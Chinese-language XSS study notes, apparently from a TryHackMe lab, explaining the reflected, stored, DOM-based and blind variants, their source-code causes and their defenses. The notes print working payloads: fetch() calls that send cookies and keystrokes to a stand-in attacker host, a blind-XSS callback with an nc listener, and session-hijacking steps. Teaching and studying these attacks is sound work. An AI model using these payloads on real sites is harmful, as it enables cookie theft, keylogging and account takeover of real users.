### 前情提要

XSS 的本质是：**攻击者让受害者的浏览器执行了恶意的 JavaScript 代码**。
要搞懂 XSS，必须先搞懂浏览器是怎么处理网页的：
1. **DOM (文档对象模型)**：浏览器把 HTML 解析成的一棵“家谱树”。JS 能读取和修改这棵树。一旦 JS 改了 DOM，网页就会立刻发生变化。
2. **URL 参数**：URL 里的 `?key=value`。因为用户可以随便输入，所以它是**不可信输入**，也是 XSS 最常见的入口。
3. **JavaScript**：运行在浏览器里的脚本。XSS 的核心 Payload 就是一段恶意的 JS 代码，它可以干任何事（偷密码、发请求）。
4. **Cookies**：存在本地的小数据（比如你的登录凭证 Session ID）。如果 JS 能读 Cookie，就能盗取账号。
   - **`HttpOnly` 标志**：极其重要！如果在 Cookie 上加了 `HttpOnly`，JS 就**读不到**这个 Cookie 了。这是防御 XSS 偷 Cookie 的核心手段。
5. **转义 (Escaping)**：把特殊的符号（比如 `<` 变成 `&lt;`），让浏览器把它当成**纯文本**显示，而不是当成代码执行。
   - *区别*：过滤（Filter）是直接不让你输入；转义是让你输入，但在显示的时候把它变成无害的字符。

### payload

**目的**：Payload = 意图（Intent）+ 伪装（Obfuscation/Adaption）
### 1. 基础 PoC（验证漏洞）
*   **Payload**：`<script>alert('XSS')</script>`
*   **目的**：弹个框，证明 JS 被执行了。真实实战中很少用，因为太吵了。
### 2. 会话窃取 (Session Stealing) - 最常见杀伤方式
*   **Payload**：
```html
<script>fetch('https://hacker.thm/steal?cookie=' + btoa(document.cookie));</script>
```

- **原理**：用 `document.cookie` 读取受害者的 Cookie，用 `btoa()` 进行 Base64 编码（防止特殊字符导致 URL 断裂），然后用 `fetch()` 把数据发送到黑客的服务器。
- _⚠️ 注意_：如果 Cookie 设置了 `HttpOnly` 标志，`document.cookie` 会返回空，这招就失效了

#### 3. 键盘记录 (Key Logger)

- **Payload**：
```html
 <script>
document.onkeypress = function(e) {
    fetch('https://hacker.thm/log?key=' + btoa(e.key));
}
</script>
```

- **原理**：监听页面的按键事件（`onkeypress`），受害者敲下的每一个字（密码、银行卡号）都会被偷偷发到黑客服务器。

#### 4. 业务逻辑攻击 (Business Logic) 

- **Payload**：`<script>user.changeEmail('attacker@hacker.thm');</script>`
- **原理**：不需要偷 Cookie，直接调用网站内部现成的 JS 函数。比如强制把受害者的邮箱改成黑客的邮箱，然后黑客通过邮箱找回密码，直接接管账号。

### 反射型XSS（非持久化，不存入数据库）


**特征**：非持久化（不存入数据库）。Payload 被应用“原样反射”回页面执行。
#### 1. 成因分析
后端代码将用户输入的参数（如 `?q=xxx`）直接打印在页面中，未进行 HTML 实体转义。
**经典源码缺陷**：

```python
q = request.args.get("q", "")
query_escaped = escape(q) # 虽然这里做了转义
return render_template("news.html", ..., query=q, query_escaped=query_escaped) # 但这里渲染的是 q，转义被绕过
```

#### 2. 攻击流程

1. 攻击者构造恶意 URL：`http://site.thm/?q=<script>alert(1)</script>`
2. 通过钓鱼邮件或聊天诱导受害者点击。
3. 受害者点击链接，浏览器将 Payload 作为代码执行。

#### 3. 实战利用与防御

- **利用**：结合 `fetch` 窃取 Cookie，或伪造密码修改请求。
- **防御**：对用户输入进行 HTML 实体转义（如 `<` 转义为 `&lt;`），并配置 Cookie 的 `HttpOnly` 属性。

### 存储型XSS（持久化，存入数据库）

**核心特征**：持久化。Payload 被保存在服务器（通常是数据库）中，每次用户访问页面时**自动触发**，无需点击恶意链接。
#### 1. 攻击与危害
*   **常见触发点**：留言板、评论区、用户个人简介、消息系统、商品评价。
*   **致命之处**：杀伤力远大于反射型。潜伏在页面中，每当有访客（特别是拥有高权限的管理员）访问该页面，就会执行你的 Payload。
*   **实战战果**：常用来打后台管理员（窃取 Admin Cookie -> 进后台 -> 拿 Shell）。
#### 2. 源码成因分析
*   **后端盲目信任**：把用户输入原样存入数据库。
*   **前端过度渲染**：模板引擎使用了类似 `|safe` 或 `v-html` 的语法，强制把用户输入当成 HTML 代码渲染，跳过了 XSS 防护。
    *   *示例（Jinja2）*：`{{ comment|safe }}` （极度危险！）
#### 3. 与反射型 XSS 的核心区别
| 特性 | 反射型 (Reflected) | 存储型 (Stored) |
| :--- | :--- | :--- |
| **数据位置** | 直接回显在 URL / 响应中 | 存入数据库 |
| **利用条件** | 必须诱导受害者点击恶意链接 | 受害者正常访问页面即可触发 |
| **杀伤力** | 单点打击 (针对特定目标) | 群体打击 (影响所有访问者) |

### 基于DOM型的XSS（客户端）

**特征**：纯客户端漏洞。Payload 从未到达服务器，服务器端的 WAF 和防御措施完全失效。
#### 1. 漏洞机制 (Source & Sink)
DOM XSS 的触发依赖于前端 JS 代码，核心是“危险源”和“危险接收器”的相遇：
- **Source（危险源）**：JS 从哪儿拿取不可信输入？如 `location.hash`、`location.search`、`document.referrer`。
- **Sink（危险接收器）**：JS 把数据塞到了哪儿？如 `innerHTML`、`document.write()`、`eval()`。
*当 JS 把 Source 拿到的数据，未经处理直接塞进 Sink 时，漏洞就产生了。*
#### 2. 靶场实操记录
- **靶场路由**：`http://10.49.179.55:5000/dom`
- **测试代码**：`<img src=x onerror="alert('Hacked you again')">`
- **底层原因**：页面上的 JS 代码可能是这样写的：
```JavaScript
  let userInput = new URLSearchParams(window.location.search).get('preview');
  document.getElementById('output').innerHTML = userInput; // 危险操作！
```

因为使用的是 `innerHTML`，浏览器把 `<img>` 渲染成了真实的图片标签；又因为 `src=x` 图片加载失败，触发了 `onerror` 事件，从而执行了 `alert()`。

#### 3. 防御策略

- **使用安全的接收器**：不要用 `innerHTML`，改用 `textContent` 或 `innerText`（把输入纯当文本处理）。
- **前端净化**：使用 `DOMPurify` 等专门的前端库对输入进行过滤。

### 盲XSS

**特征**：Payload 被存储在服务器，但**攻击者无法直接看到回显**（不可见）。只有当后台管理员或员工在私密面板中查看该内容时，脚本才会自动执行。
**本质**：存储型 XSS 的一种特殊变体（通常存在于后台）。
#### 1. 核心思路：回调 (Callback)
你无法直接确认漏洞是否存在，因此必须让 Payload 主动向你的服务器发起请求。
- **常见工具**：XSS Hunter Express、自己搭的 Netcat 监听器。
- **Payload 结构**：
```JavaScript
<script>
    fetch('http://攻击者_IP:端口?cookie=' + btoa(document.cookie));
  </script>
```

- **监听命令**：`nc -nlvp 9001`
- **获取回显**：`GET /?cookie=YWRtaW49ZmFsc2U7IHNlc3Npb249MWQ3OWYwZDQyMWU1NTNkNTNkMTM1MGMwM2E1MGY1Njk=`
- **Base64 解码**：`admin=false; session=1d79f0d421e553d53d1350c03a50f569`

#### 2. 后续利用 (Session Hijacking)
拿到 `session` 后，打开浏览器的开发者工具 (F12) -> Application/存储 -> Cookies，把原站点的 Cookie 替换成抓取到的这个 `session`，刷新页面即可完全接管受害者账号，无需密码。
